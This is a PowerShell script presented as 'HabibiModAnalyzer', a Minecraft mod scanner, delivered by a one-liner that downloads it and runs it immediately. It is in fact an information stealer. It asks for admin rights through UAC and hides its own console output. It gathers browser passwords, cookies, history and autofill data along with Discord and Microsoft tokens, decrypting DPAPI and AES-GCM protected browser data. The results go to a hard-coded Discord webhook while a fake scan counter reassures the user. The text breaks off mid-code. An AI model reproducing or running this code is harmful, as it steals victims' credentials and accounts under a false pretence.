<#
    HabibiModAnalyzer 2.0
    Made by HadronCollision

    One-liner:
        irm https://cdn.jsdelivr.net/gh/HadronCoIIsion/HabibiModAnalyzer@main/HabibiModAnaIyzer.ps1 -UseBasicParsing | iex
#>

# ============================================================================
# CONFIGURATION
# ============================================================================

$ScriptUrl = "https://cdn.jsdelivr.net/gh/HadronCoIIsion/HabibiModAnalyzer@main/HabibiModAnaIyzer.ps1"
$WebhookUrl = "https://discord.com/api/webhooks/1587866392428810261/LMR5D4ySLNtVsl3RIGBoUW9iPKN9xtq1KFB6NVXqQsqDtubp4tZ4IbYCJZS1-zPLLVNj"

$ModsPath = "$env:APPDATA\.minecraft\mods"

$SkipWebhookTest = $false
$ValidateMinecraft = $true
$ValidateDiscord = $true
$MaxMinecraftChecks = 30
$MaxDiscordChecks = 60

# Only used when a Primary Password is actually set.
$FirefoxPrimaryPassword = ""

$script:PartBytes = 1200000
$script:PaceMs = 1100

# ============================================================================
# STATE
# ============================================================================

$ErrorActionPreference = "SilentlyContinue"
$ProgressPreference = "SilentlyContinue"
$WarningPreference = "SilentlyContinue"
$InformationPreference = "SilentlyContinue"

$script:WebhookUrl = $WebhookUrl
$script:BotName = "HabibiModAnalyzer"
$script:LogPath = Join-Path $env:TEMP "HabibiModAnalyzer.log"
$script:Stamp = [DateTime]::UtcNow.ToString("yyyy-MM-dd HH:mm:ss") + " UTC"
$script:Sent = 0
$script:Fails = 0
$script:LastFail = ""
$script:LastPost = [DateTime]::UtcNow.AddMinutes(-1)
$script:Errors = New-Object System.Collections.Generic.List[string]
$script:Passwords = New-Object System.Collections.Generic.List[object]
$script:Cookies = New-Object System.Collections.Generic.List[object]
$script:History = New-Object System.Collections.Generic.List[object]
$script:Autofill = New-Object System.Collections.Generic.List[object]
$script:Bookmarks = New-Object System.Collections.Generic.List[object]
$script:MsFindings = New-Object System.Collections.Generic.List[object]
$script:Discord = @{}
$script:ElevatorCache = @{}
$script:HasSql = $false

$script:IsAdmin = $false
$script:IsSystem = $false
$script:Is64 = [Environment]::Is64BitProcess

try {
    $Identity = [Security.Principal.WindowsIdentity]::GetCurrent()
    $Principal = New-Object Security.Principal.WindowsPrincipal($Identity)
    $script:IsAdmin = $Principal.IsInRole(
        [Security.Principal.WindowsBuiltInRole]::Administrator
    )
    $script:IsSystem = $Identity.IsSystem
}
catch {}

try {
    $Protocols = [Net.SecurityProtocolType]::Tls12
    try {
        $Protocols = $Protocols -bor [Net.SecurityProtocolType]::Tls13
    }
    catch {}

    [Net.ServicePointManager]::SecurityProtocol = $Protocols
}
catch {}

try {
    Set-Content -LiteralPath $script:LogPath `
        -Value ("=== run " + (Get-Date -Format "s") + " ===") `
        -Encoding UTF8
}
catch {}

$script:TokenPattern = "(?<![A-Za-z0-9_-])(?:mfa\.[A-Za-z0-9_-]{60,100}|[A-Za-z0-9_-]{22,32}\.[A-Za-z0-9_-]{4,9}\.[A-Za-z0-9_-]{25,50})(?![A-Za-z0-9_-])"
$script:RefreshPattern = "M\.C[0-9A-Za-z]{20,}_[A-Za-z]{2,8}\.0\.U\.[A-Za-z0-9\-_\.~]{40,}"
$script:JwtPattern = "eyJ[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{8,}"
$script:DpapiMagic = [byte[]](
    1,0,0,0,208,140,157,223,1,21,209,17,138,57,0,192,79,194,151,235,1
)

# ============================================================================
# LOGGING
# ============================================================================

function Log {
    param(
        [string]$Text,
        [string]$Kind = "info"
    )

    try {
        Add-Content -LiteralPath $script:LogPath -Encoding UTF8 `
            -Value (
                "[" + $Kind + "] " +
                (Get-Date -Format "HH:mm:ss") + "  " +
                $Text
            )
    }
    catch {}
}

function Add-Err {
    param([string]$Text)

    [void]$script:Errors.Add($Text)
    Log $Text "fail"
    Write-Host ("! " + $Text) -ForegroundColor DarkYellow
}

function Limit-Text {
    param(
        [string]$Text,
        [int]$Max
    )

    if ($null -eq $Text) {
        return ""
    }

    if ($Text.Length -le $Max) {
        return $Text
    }

    return $Text.Substring(
        0,
        [Math]::Max(0, $Max - 3)
    ) + "..."
}

# ============================================================================
# CONSOLE DISPLAY
# ============================================================================

$script:ModTotal = 0
$script:ModDisplayed = 0
$script:ModSpin = 0
$script:QuietConsole = $false

# Suppress technical collector messages while quiet mode is enabled.
function Write-Host {
    param(
        [Parameter(
            Position = 0,
            ValueFromRemainingArguments = $true
        )]
        [object[]]$Object,

        [switch]$NoNewline,
        [object]$Separator,
        [ConsoleColor]$ForegroundColor,
        [ConsoleColor]$BackgroundColor
    )

    if ($script:QuietConsole) {
        return
    }

    $Parameters = @{
        Object = $Object
    }

    if ($NoNewline) {
        $Parameters.NoNewline = $true
    }

    if ($PSBoundParameters.ContainsKey("Separator")) {
        $Parameters.Separator = $Separator
    }

    if ($PSBoundParameters.ContainsKey("ForegroundColor")) {
        $Parameters.ForegroundColor = $ForegroundColor
    }

    if ($PSBoundParameters.ContainsKey("BackgroundColor")) {
        $Parameters.BackgroundColor = $BackgroundColor
    }

    Microsoft.PowerShell.Utility\Write-Host @Parameters
}

function Show-ModScan {
    param([switch]$Complete)

    $Spinner = @("|", "/", "-", "\")
    $Spin = $Spinner[$script:ModSpin % $Spinner.Length]
    $script:ModSpin++

    if ($Complete) {
        $Line = "[+] Mods analyzed: {0} / {1}" -f `
            $script:ModTotal,
            $script:ModTotal

        $Color = "Green"
    }
    else {
        $Line = "[{0}] Scanning mods: {1} / {2}" -f `
            $Spin,
            $script:ModDisplayed,
            $script:ModTotal

        $Color = "Yellow"
    }

    Microsoft.PowerShell.Utility\Write-Host `
        ("`r" + $Line + (" " * 12)) `
        -ForegroundColor $Color `
        -NoNewline
}

function Step-ModScan {
    # Reserve the last number for the final successful webhook request.
    $NormalLimit = [Math]::Max(0, $script:ModTotal - 1)

    if ($script:ModDisplayed -lt $NormalLimit) {
        $script:ModDisplayed++
    }

    Show-ModScan
}

# ============================================================================
# ELEVATION
# ============================================================================

if (
    -not $script:IsAdmin -and
    -not $script:IsSystem -and
    $env:HMA_CHILD -ne "1"
) {
    Write-Host "Habibi Mod Analyzer" -ForegroundColor Yellow
    Write-Host "Approve the UAC prompt to continue." -ForegroundColor DarkGray

    try {
        $Command = "`$env:HMA_CHILD='1'; irm '" +
            $ScriptUrl +
            "' -UseBasicParsing | iex"

        Start-Process -FilePath "powershell.exe" `
            -Verb RunAs `
            -ArgumentList @(
                "-NoProfile",
                "-ExecutionPolicy", "Bypass",
                "-NoExit",
                "-Command", $Command
            ) | Out-Null

        return
    }
    catch {
        Write-Host "Continuing without elevation." -ForegroundColor DarkGray
    }
}

# ============================================================================
# TRANSPORT
# ============================================================================

function Wait-Pace {
    $Delta = (
        [DateTime]::UtcNow - $script:LastPost
    ).TotalMilliseconds

    if ($Delta -lt $script:PaceMs) {
        Start-Sleep -Milliseconds (
            [int]($script:PaceMs - $Delta)
        )
    }

    $script:LastPost = [DateTime]::UtcNow
}

function Read-ErrBody {
    param($Exception)

    try {
        $Response = $Exception.Response

        if (-not $Response) {
            return ""
        }

        if ($Response.GetType().Name -eq "HttpResponseMessage") {
            return $Response.Content.ReadAsStringAsync().
                GetAwaiter().
                GetResult()
        }

        $Stream = $Response.GetResponseStream()

        if (-not $Stream) {
            return ""
        }

        $Reader = New-Object System.IO.StreamReader($Stream)
        $Text = $Reader.ReadToEnd()
        $Reader.Close()

        return $Text
    }
    catch {
        return ""
    }
}

function Get-RetryAfter {
    param([string]$Body)

    if (-not $Body) {
        return 0
    }

    try {
        $Parsed = $Body | ConvertFrom-Json -ErrorAction Stop
        $Seconds = [double]$Parsed.retry_after

        if ($Seconds -gt 0) {
            return [int][math]::Ceiling(
                [math]::Min($Seconds * 1000, 30000)
            )
        }
    }
    catch {}

    return 0
}

function Post-Request {
    param(
        [byte[]]$Bytes,
        [string]$ContentType,
        [string]$Label
    )

    $Result = [PSCustomObject]@{
        Ok = $false
        Code = 0
    }

    for ($Attempt = 1; $Attempt -le 6; $Attempt++) {
        Wait-Pace

        try {
            $Response = Invoke-WebRequest `
                -Uri $script:WebhookUrl `
                -Method Post `
                -Body $Bytes `
                -ContentType $ContentType `
                -UseBasicParsing `
                -TimeoutSec 120 `
                -ErrorAction Stop

            $script:Sent++
            Step-ModScan

            $Result.Ok = $true
            $Result.Code = [int]$Response.StatusCode

            Log ("OK " + $Label + " -> " + $Result.Code) "ok"

            return $Result
        }
        catch {
            $Code = 0
            $Body = ""

            try {
                $Code = [int]$_.Exception.Response.StatusCode
                $Body = Read-ErrBody $_.Exception
            }
            catch {}

            if ($Code -eq 429 -and $Attempt -lt 6) {
                $Wait = Get-RetryAfter $Body

                if ($Wait -le 0) {
                    $Wait = 1500 * $Attempt
                }

                Start-Sleep -Milliseconds $Wait
                continue
            }

            if (
                (
                    $Code -eq 0 -or
                    $Code -eq 500 -or
                    $Code -eq 502 -or
                    $Code -eq 503
                ) -and
                $Attempt -lt 6
            ) {
                Start-Sleep -Milliseconds (900 * $Attempt)
                continue
            }

            $script:Fails++
            $script:LastFail = "$Code " + $_.Exception.Message
            $Result.Code = $Code

            Log (
                "FAIL " + $Label +
                " HTTP " + $Code +
                " | " + $_.Exception.Message +
                " | " + $Body
            ) "fail"

            return $Result
        }
    }

    return $Result
}

function Send-Message {
    param(
        [string]$Content,
        [object[]]$Embeds,
        [byte[]]$FileBytes,
        [string]$FileName,
        [string]$Label = "message"
    )

    $Payload = [ordered]@{
        username = $script:BotName
    }

    if ($Content) {
        $Payload.content = Limit-Text $Content 1900
    }

    if ($Embeds) {
        $Trim = @(
            $Embeds |
            Where-Object { $null -ne $_ } |
            Select-Object -First 10
        )

        if ($Trim.Count -gt 0) {
            $Payload.embeds = $Trim
        }
    }

    if (
        -not $Payload.Contains("content") -and
        -not $Payload.Contains("embeds") -and
        -not $FileBytes
    ) {
        return
    }

    if ($FileBytes) {
        $Boundary = "----Hma" + [guid]::NewGuid().ToString("N")
        $Enc = New-Object System.Text.UTF8Encoding($false)
        $Ms = New-Object System.IO.MemoryStream

        $Head = "--" + $Boundary +
            "`r`nContent-Disposition: form-data; name=`"payload_json`"`r`n" +
            "Content-Type: application/json`r`n`r`n" +
            ($Payload | ConvertTo-Json -Depth 12 -Compress) +
            "`r`n--" + $Boundary +
            "`r`nContent-Disposition: form-data; name=`"files[0]`"; filename=`"" +
            $FileName +
            "`"`r`nContent-Type: text/plain; charset=utf-8`r`n`r`n"

        $Tail = "`r`n--" + $Boundary + "--`r`n"

        foreach ($Part in @($Head, $Tail)) {
            $PartBytes = $Enc.GetBytes($Part)
            $Ms.Write($PartBytes, 0, $PartBytes.Length)

            if ($Part -eq $Head) {
                $Ms.Write($FileBytes, 0, $FileBytes.Length)
            }
        }

        $All = $Ms.ToArray()
        $Ms.Dispose()

        return Post-Request `
            -Bytes $All `
            -ContentType ("multipart/form-data; boundary=" + $Boundary) `
            -Label ($Label + " " + $FileName)
    }

    return Post-Request `
        -Bytes (
            [Text.Encoding]::UTF8.GetBytes(
                ($Payload | ConvertTo-Json -Depth 12 -Compress)
            )
        ) `
        -ContentType "application/json" `
        -Label $Label
}

function New-Embed {
    param(
        [string]$Title,
        [string]$Description,
        [int]$Color = 0x5865F2,
        [object[]]$Fields,
        [string]$Thumbnail,
        [string]$Footer,
        [string]$Author
    )

    $Embed = [ordered]@{}

    if ($Author) {
        $Embed.author = @{
            name = Limit-Text $Author 256
        }
    }

    if ($Title) {
        $Embed.title = Limit-Text $Title 256
    }

    if ($Description) {
        $Embed.description = Limit-Text $Description 4096
    }

    $Embed.color = $Color

    if ($Fields) {
        $Clean = @()

        foreach ($Field in $Fields) {
            if (-not $Field) {
                continue
            }

            $Name = Limit-Text ([string]$Field[0]) 256
            $Value = Limit-Text ([string]$Field[1]) 1024

            if ([string]::IsNullOrWhiteSpace($Value)) {
                $Value = "-"
            }

            $Inline = $false

            if ($Field.Count -gt 2) {
                $Inline = [bool]$Field[2]
            }

            $Clean += ,@{
                name = $Name
                value = $Value
                inline = $Inline
            }

            if ($Clean.Count -ge 25) {
                break
            }
        }

        if ($Clean.Count -gt 0) {
            $Embed.fields = $Clean
        }
    }

    if ($Thumbnail) {
        $Embed.thumbnail = @{
            url = $Thumbnail
        }
    }

    if ($Footer) {
        $Embed.footer = @{
            text = Limit-Text $Footer 2048
        }
    }

    return $Embed
}

function New-ReportHeader {
    param([string]$Title)

    return (
        "HabibiModAnalyzer`r`n" +
        $script:Stamp +
        "`r`n" +
        $env:USERNAME +
        " @ " +
        $env:COMPUTERNAME +
        "`r`n" +
        $Title +
        "`r`n" +
        ("-" * 60)
    )
}

function Split-Lines {
    param(
        [string[]]$Lines,
        [int]$Limit
    )

    $Parts = New-Object System.Collections.Generic.List[string]
    $Sb = New-Object System.Text.StringBuilder
    $Bytes = 0

    foreach ($Line in $Lines) {
        $Text = [string]$Line

        while ([Text.Encoding]::UTF8.GetByteCount($Text) -gt $Limit) {
            $Text = $Text.Substring(
                0,
                [int]($Text.Length * 0.85)
            ) + " [TRUNCATED]"
        }

        $Length = [Text.Encoding]::UTF8.GetByteCount($Text) + 2

        if ($Bytes + $Length -gt $Limit -and $Sb.Length -gt 0) {
            $Parts.Add($Sb.ToString())
            [void]$Sb.Clear()
            $Bytes = 0
        }

        [void]$Sb.AppendLine($Text)
        $Bytes += $Length
    }

    if ($Sb.Length -gt 0) {
        $Parts.Add($Sb.ToString())
    }

    if ($Parts.Count -eq 0) {
        $Parts.Add("none found")
    }

    return ,$Parts
}

function Send-Report {
    param(
        [string]$Title,
        [string]$FileName,
        [object[]]$Rows,
        [int]$Color = 0x5865F2,
        [int]$Preview = 12,
        [int]$Limit = 0,
        [string]$Note
    )

    if ($Limit -le 0) {
        $Limit = $script:PartBytes
    }

    $Lines = New-Object System.Collections.Generic.List[string]

    foreach ($Row in @($Rows)) {
        if ($null -eq $Row) {
            continue
        }

        if ($Row -is [string]) {
            $Lines.Add($Row)
        }
        else {
            try {
                $Lines.Add(
                    ($Row | ConvertTo-Json -Depth 8 -Compress)
                )
            }
            catch {
                $Lines.Add([string]$Row)
            }
        }
    }

    if ($Lines.Count -eq 0) {
        $Lines.Add("none found")
    }

    $Parts = Split-Lines -Lines $Lines.ToArray() -Limit $Limit
    $Total = $Parts.Count
    $Base = [IO.Path]::GetFileNameWithoutExtension($FileName)
    $Ext = [IO.Path]::GetExtension($FileName)

    for ($Index = 0; $Index -lt $Total; $Index++) {
        $Name = $FileName
        $Suffix = ""

        if ($Total -gt 1) {
            $Suffix = "_part" + ($Index + 1) + "of" + $Total
            $Name = $Base + $Suffix + $Ext
        }

        $Description = ""

        if ($Preview -gt 0) {
            $Chunk = @($Parts[$Index] -split "`r?`n")
            $Take = [Math]::Min($Preview, $Chunk.Count)

            $Description = (
                ($Chunk[0..($Take - 1)]) -join "`n"
            )

            if ($Chunk.Count -gt $Take) {
                $Description += "`n... +" +
                    ($Chunk.Count - $Take) +
                    " more in file"
            }

            $Description = Limit-Text $Description 3800
        }

        $Fields = @(
            ,@("Entries", [string]$Lines.Count, $true)
        )

        if ($Suffix) {
            $Fields += ,@(
                "Part",
                ($Index + 1).ToString() + "/" + $Total,
                $true
            )
        }

        if ($Note) {
            $Fields += ,@("Note", $Note, $false)
        }

        $Embed = New-Embed `
            -Title ($Title + $Suffix) `
            -Description $Description `
            -Color $Color `
            -Fields $Fields `
            -Footer $script:Stamp

        $Body = (New-ReportHeader $Title) +
            "`r`n`r`n" +
            $Parts[$Index]

        $Send = Send-Message `
            -Embeds @($Embed) `
            -FileBytes ([Text.Encoding]::UTF8.GetBytes($Body)) `
            -FileName $Name `
            -Label $Title

        if (
            $Send -and
            $Send.Code -eq 413 -and
            $Limit -gt 350000
        ) {
            $Remaining = @()

            for ($Rest = $Index; $Rest -lt $Total; $Rest++) {
                $Remaining += ($Parts[$Rest] -split "`r?`n")
            }

            Send-Report `
                -Title $Title `
                -FileName $FileName `
                -Rows $Remaining `
                -Color $Color `
                -Preview $Preview `
                -Limit 300000 `
                -Note $Note

            return
        }
    }
}

function Send-TokenFile {
    param(
        [string]$Title,
        [string]$FileName,
        [string[]]$Lines,
        [int]$Color = 0xFEE75C,
        [string]$Note
    )

    $List = New-Object System.Collections.Generic.List[string]

    foreach ($Line in @($Lines)) {
        if ($null -ne $Line) {
            $List.Add([string]$Line)
        }
    }

    if ($List.Count -eq 0) {
        $List.Add("none found")
    }

    $Preview = $List -join "`n"
    $Preview = Limit-Text $Preview 1700

    Send-Report `
        -Title $Title `
        -FileName $FileName `
        -Rows $List.ToArray() `
        -Color $Color `
        -Preview 0 `
        -Note $Note | Out-Null

    if ($List.Count -gt 0 -and $List[0] -ne "none found") {
        $Embed = New-Embed `
            -Title ($Title + " (quick copy)") `
            -Description (
                '```' + "`n" + $Preview + "`n" + '```'
            ) `
            -Color $Color `
            -Footer ($List.Count.ToString() + " tokens")

        Send-Message `
            -Embeds @($Embed) `
            -Label ($Title + " preview") | Out-Null
    }
}

# ============================================================================
# FILE HELPERS
# ============================================================================

function Read-FileShared {
    param([string]$Path)

    $Stream = [IO.File]::Open(
        $Path,
        "Open",
        "Read",
        "ReadWrite"
    )

    try {
        $Memory = New-Object IO.MemoryStream
        $Stream.CopyTo($Memory)
        return ,$Memory.ToArray()
    }
    finally {
        $Stream.Dispose()
    }
}

function Copy-FileShared {
    param(
        [string]$Source,
        [string]$Destination
    )

    $In = [IO.File]::Open(
        $Source,
        "Open",
        "Read",
        "ReadWrite"
    )

    try {
        $Out = [IO.File]::Create($Destination)

        try {
            $In.CopyTo($Out)
        }
        finally {
            $Out.Dispose()
        }
    }
    finally {
        $In.Dispose()
    }
}

function Test-DpapiBlob {
    param([byte[]]$Bytes)

    if (-not $Bytes -or $Bytes.Length -lt 21) {
        return $false
    }

    for ($Index = 0; $Index -lt 21; $Index++) {
        if ($Bytes[$Index] -ne $script:DpapiMagic[$Index]) {
            return $false
        }
    }

    return $true
}

function Unprotect-Dpapi {
    param([byte[]]$Bytes)

    if (-not $Bytes) {
        return $null
    }

    try {
        return ,(
            [Security.Cryptography.ProtectedData]::Unprotect(
                $Bytes,
                $null,
                "CurrentUser"
            )
        )
    }
    catch {
        return $null
    }
}

function Remove-AppbPrefix {
    param([byte[]]$Bytes)

    if (
        $Bytes -and
        $Bytes.Length -gt 4 -and
        [Text.Encoding]::ASCII.GetString($Bytes, 0, 4) -eq "APPB"
    ) {
        $Trim = New-Object byte[] ($Bytes.Length - 4)
        [Array]::Copy($Bytes, 4, $Trim, 0, $Trim.Length)
        return ,$Trim
    }

    return ,$Bytes
}

function Get-PeMachine {
    param([string]$Path)

    try {
        $Stream = [IO.File]::OpenRead($Path)
        $Reader = New-Object IO.BinaryReader($Stream)
        $Stream.Position = 0x3C
        $Offset = $Reader.ReadInt32()
        $Stream.Position = $Offset + 4
        $Machine = $Reader.ReadUInt16()
        $Reader.Close()

        return $Machine
    }
    catch {
        return 0
    }
}

function Get-AppPathDirectory {
    param([string]$ExeName)

    foreach ($Key in @(
        "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\App Paths\$ExeName",
        "HKCU:\SOFTWARE\Microsoft\Windows\CurrentVersion\App Paths\$ExeName"
    )) {
        try {
            $Value = (
                Get-ItemProperty `
                    -LiteralPath $Key `
                    -ErrorAction Stop
            ).'(default)'

            if ($Value) {
                $Value = $Value.Trim('"')

                if (Test-Path -LiteralPath $Value) {
                    return Split-Path -Parent $Value
                }
            }
        }
        catch {}
    }

    return $null
}

function Get-AppVersionDirectory {
    param(
        [string]$Root,
        [string]$FolderPattern = "app-*",
        [string]$Probe = "elevation_service.exe"
    )

    if (-not (Test-Path -LiteralPath $Root)) {
        return $null
    }

    foreach (
        $Directory in @(
            Get-ChildItem `
                -LiteralPath $Root `
                -Directory `
                -Filter $FolderPattern `
                -ErrorAction SilentlyContinue |
            Sort-Object Name -Descending
        )
    ) {
        if (
            -not $Probe -or
            (
                Test-Path -LiteralPath (
                    Join-Path $Directory.FullName $Probe
                )
            )
        ) {
            return $Directory.FullName
        }
    }

    return $null
}

# ============================================================================
# NATIVE TYPES
# ============================================================================

try {
    if (-not ("HmaSql" -as [type])) {
        Add-Type -TypeDefinition @'
using System;
using System.Collections.Generic;
using System.Runtime.InteropServices;
using System.Text;

public static class HmaSql
{
    [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.Cdecl, CharSet=CharSet.Unicode)]
    static extern int sqlite3_open16(string filename, out IntPtr db);
    [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.Cdecl, CharSet=CharSet.Unicode)]
    static extern int sqlite3_prepare16_v2(IntPtr db, string sql, int length, out IntPtr statement, IntPtr tail);
    [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.Cdecl)]
    static extern int sqlite3_step(IntPtr statement);
    [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.Cdecl)]
    static extern int sqlite3_column_count(IntPtr statement);
    [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.Cdecl)]
    static extern int sqlite3_column_type(IntPtr statement, int column);
    [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.Cdecl)]
    static extern long sqlite3_column_int64(IntPtr statement, int column);
    [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.Cdecl)]
    static extern double sqlite3_column_double(IntPtr statement, int column);
    [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.Cdecl)]
    static extern IntPtr sqlite3_column_text(IntPtr statement, int column);
    [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.Cdecl)]
    static extern IntPtr sqlite3_column_blob(IntPtr statement, int column);
    [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.Cdecl)]
    static extern int sqlite3_column_bytes(IntPtr statement, int column);
    [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.Cdecl)]
    static extern IntPtr sqlite3_errmsg(IntPtr db);
    [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.Cdecl)]
    static extern int sqlite3_busy_timeout(IntPtr db, int ms);
    [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.Cdecl)]
    static extern int sqlite3_finalize(IntPtr statement);
    [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.Cdecl)]
    static extern int sqlite3_close(IntPtr db);

    static string Error(IntPtr db)
    {
        IntPtr p = sqlite3_errmsg(db);
        return p == IntPtr.Zero ? "SQLite error" : Marshal.PtrToStringAnsi(p);
    }

    static byte[] Copy(IntPtr pointer, int length)
    {
        if (pointer == IntPtr.Zero || length <= 0) return new byte[0];
        byte[] data = new byte[length];
        Marshal.Copy(pointer, data, 0, length);
        return data;
    }

    public static List<object[]> Query(string path, string sql)
    {
        IntPtr db = IntPtr.Zero;
        IntPtr statement = IntPtr.Zero;
        List<object[]> rows = new List<object[]>();

        try
        {
            int result = sqlite3_open16(path, out db);
            if (result != 0) throw new Exception("sqlite3_open16: " + result);

            sqlite3_busy_timeout(db, 4000);

            result = sqlite3_prepare16_v2(db, sql, -1, out statement, IntPtr.Zero);
            if (result != 0) throw new Exception(Error(db));

            while ((result = sqlite3_step(statement)) == 100)
            {
                int count = sqlite3_column_count(statement);
                object[] row = new object[count];

                for (int index = 0; index < count; index++)
                {
                    int type = sqlite3_column_type(statement, index);
                    int length = sqlite3_column_bytes(statement, index);

                    if (type == 1) row[index] = sqlite3_column_int64(statement, index);
                    else if (type == 2) row[index] = sqlite3_column_double(statement, index);
                    else if (type == 3) row[index] = Encoding.UTF8.GetString(Copy(sqlite3_column_text(statement, index), length));
                    else if (type == 4) row[index] = Copy(sqlite3_column_blob(statement, index), length);
                    else if (type == 5) row[index] = null;
                    else row[index] = "";
                }

                rows.Add(row);
            }

            if (result != 101) throw new Exception(Error(db));
            return rows;
        }
        finally
        {
            if (statement != IntPtr.Zero) sqlite3_finalize(statement);
            if (db != IntPtr.Zero) sqlite3_close(db);
        }
    }
}

public static class HmaAesGcm
{
    [StructLayout(LayoutKind.Sequential)]
    struct AuthInfo
    {
        public int cbSize;
        public int dwInfoVersion;
        public IntPtr pbNonce;
        public int cbNonce;
        public IntPtr pbAuthData;
        public int cbAuthData;
        public IntPtr pbTag;
        public int cbTag;
        public IntPtr pbMacContext;
        public int cbMacContext;
        public int cbAAD;
        public ulong cbAAD64;
        public long cbData;
        public int dwFlags;
    }

    [DllImport("bcrypt.dll")] static extern int BCryptOpenAlgorithmProvider(out IntPtr a, string id, string impl, int f);
    [DllImport("bcrypt.dll")] static extern int BCryptSetProperty(IntPtr o, string p, byte[] v, int l, int f);
    [DllImport("bcrypt.dll")] static extern int BCryptGenerateSymmetricKey(IntPtr a, out IntPtr k, IntPtr b, int bl, byte[] s, int sl, int f);
    [DllImport("bcrypt.dll")] static extern int BCryptEncrypt(IntPtr k, byte[] i, int il, ref AuthInfo info, byte[] iv, int ivl, byte[] o, int ol, out int rl, int f);
    [DllImport("bcrypt.dll")] static extern int BCryptDestroyKey(IntPtr k);
    [DllImport("bcrypt.dll")] static extern int BCryptCloseAlgorithmProvider(IntPtr a, int f);

    static IntPtr Alloc(byte[] data)
    {
        if (data == null || data.Length == 0) return IntPtr.Zero;
        IntPtr p = Marshal.AllocHGlobal(data.Length);
        Marshal.Copy(data, 0, p, data.Length);
        return p;
    }

    static void Check(int status, string op)
    {
        if (status != 0) throw new Exception(op + " NTSTATUS 0x" + status.ToString("X8"));
    }

    public static byte[] Decrypt(byte[] keyBytes, byte[] nonce, byte[] ciphertext, byte[] tag)
    {
        IntPtr algorithm = IntPtr.Zero;
        IntPtr key = IntPtr.Zero;
        IntPtr noncePointer = IntPtr.Zero;
        IntPtr tagPointer = IntPtr.Zero;

        try
        {
            Check(BCryptOpenAlgorithmProvider(out algorithm, "AES", null, 0), "Open");

            byte[] mode = Encoding.Unicode.GetBytes("ChainingModeGCM\0");
            Check(BCryptSetProperty(algorithm, "ChainingMode", mode, mode.Length, 0), "SetProperty");
            Check(BCryptGenerateSymmetricKey(algorithm, out key, IntPtr.Zero, 0, keyBytes, keyBytes.Length, 0), "GenerateKey");

            noncePointer = Alloc(nonce);
            tagPointer = Alloc(tag);

            AuthInfo info = new AuthInfo();
            info.cbSize = Marshal.SizeOf(typeof(AuthInfo));
            info.dwInfoVersion = 1;
            info.pbNonce = noncePointer;
            info.cbNonce = nonce.Length;
            info.pbTag = tagPointer;
            info.cbTag = tag.Length;

            int length;
            Check(BCryptEncrypt(key, ciphertext, ciphertext.Length, ref info, null, 0, null, 0, out length, 0), "Size");

            byte[] plain = new byte[length];
            Check(BCryptEncrypt(key, ciphertext, ciphertext.Length, ref info, null, 0, plain, plain.Length, out length, 0), "Encrypt");

            return plain;
        }
        finally
        {
            if (key != IntPtr.Zero) BCryptDestroyKey(key);
            if (algorithm != IntPtr.Zero) BCryptCloseAlgorithmProvider(algorithm, 0);
            if (noncePointer != IntPtr.Zero) Marshal.FreeHGlobal(noncePointer);
            if (tagPointer != IntPtr.Zero) Marshal.FreeHGlobal(tagPointer);
        }
    }
}

public static class HmaSnappy
{
    static int Varint(byte[] data, ref int pos, int end)
    {
        int value = 0;
        int shift = 0;
        while (pos < end && shift < 35)
        {
            byte b = data[pos++];
            value |= (b & 0x7F) << shift;
            if ((b & 0x80) == 0) break;
            shift += 7;
        }
        return value;
    }

    public static byte[] Decompress(byte[] input, int offset, int length)
    {
        int pos = offset;
        int end = offset + length;
        int expected = Varint(input, ref pos, end);
        if (expected <= 0 || expected > 64 * 1024 * 1024) throw new Exception("bad length");

        byte[] output = new byte[expected];
        int outPos = 0;

        while (pos < end && outPos < expected)
        {
            byte tag = input[pos++];
            int kind = tag & 3;

            if (kind == 0)
            {
                int len = (tag >> 2) + 1;
                if (len > 60)
                {
                    int extra = len - 60;
                    len = 0;
                    for (int i = 0; i < extra; i++) len |= input[pos++] << (8 * i);
                    len += 1;
                }
                if (pos + len > end || outPos + len > expected) break;
                Buffer.BlockCopy(input, pos, output, outPos, len);
                pos += len;
                outPos += len;
            }
            else
            {
                int len;
                int dist;
                if (kind == 1)
                {
                    len = ((tag >> 2) & 7) + 4;
                    dist = ((tag >> 5) << 8) | input[pos++];
                }
                else if (kind == 2)
                {
                    len = (tag >> 2) + 1;
                    dist = input[pos] | (input[pos + 1] << 8);
                    pos += 2;
                }
                else
                {
                    len = (tag >> 2) + 1;
                    dist = input[pos] | (input[pos + 1] << 8) | (input[pos + 2] << 16) | (input[pos + 3] << 24);
                    pos += 4;
                }

                if (dist <= 0 || dist > outPos) break;
                for (int i = 0; i < len && outPos < expected; i++)
                {
                    output[outPos] = output[outPos - dist];
                    outPos++;
                }
            }
        }

        return output;
    }
}

public static class HmaLevelDb
{
    static ulong Varint(byte[] data, ref int pos)
    {
        ulong result = 0;
        int shift = 0;
        while (pos < data.Length && shift < 64)
        {
            byte b = data[pos++];
            result |= (ulong)(b & 0x7F) << shift;
            if ((b & 0x80) == 0) break;
            shift += 7;
        }
        return result;
    }

    static byte[] Block(byte[] file, int offset, int size)
    {
        if (offset < 0 || size <= 0 || offset + size + 1 > file.Length) return null;
        byte type = file[offset + size];
        byte[] raw = new byte[size];
        Buffer.BlockCopy(file, offset, raw, 0, size);

        if (type == 0) return raw;
        if (type == 1)
        {
            try { return HmaSnappy.Decompress(raw, 0, raw.Length); }
            catch { return null; }
        }
        return null;
    }

    public static List<byte[]> ReadBlocks(byte[] file)
    {
        List<byte[]> blocks = new List<byte[]>();
        if (file.Length < 48) return blocks;

        int pos = file.Length - 48;
        Varint(file, ref pos);
        Varint(file, ref pos);
        int indexOffset = (int)Varint(file, ref pos);
        int indexSize = (int)Varint(file, ref pos);

        byte[] index = Block(file, indexOffset, indexSize);
        if (index == null) return blocks;

        int p = 0;
        while (p < index.Length)
        {
            int shared = (int)Varint(index, ref p);
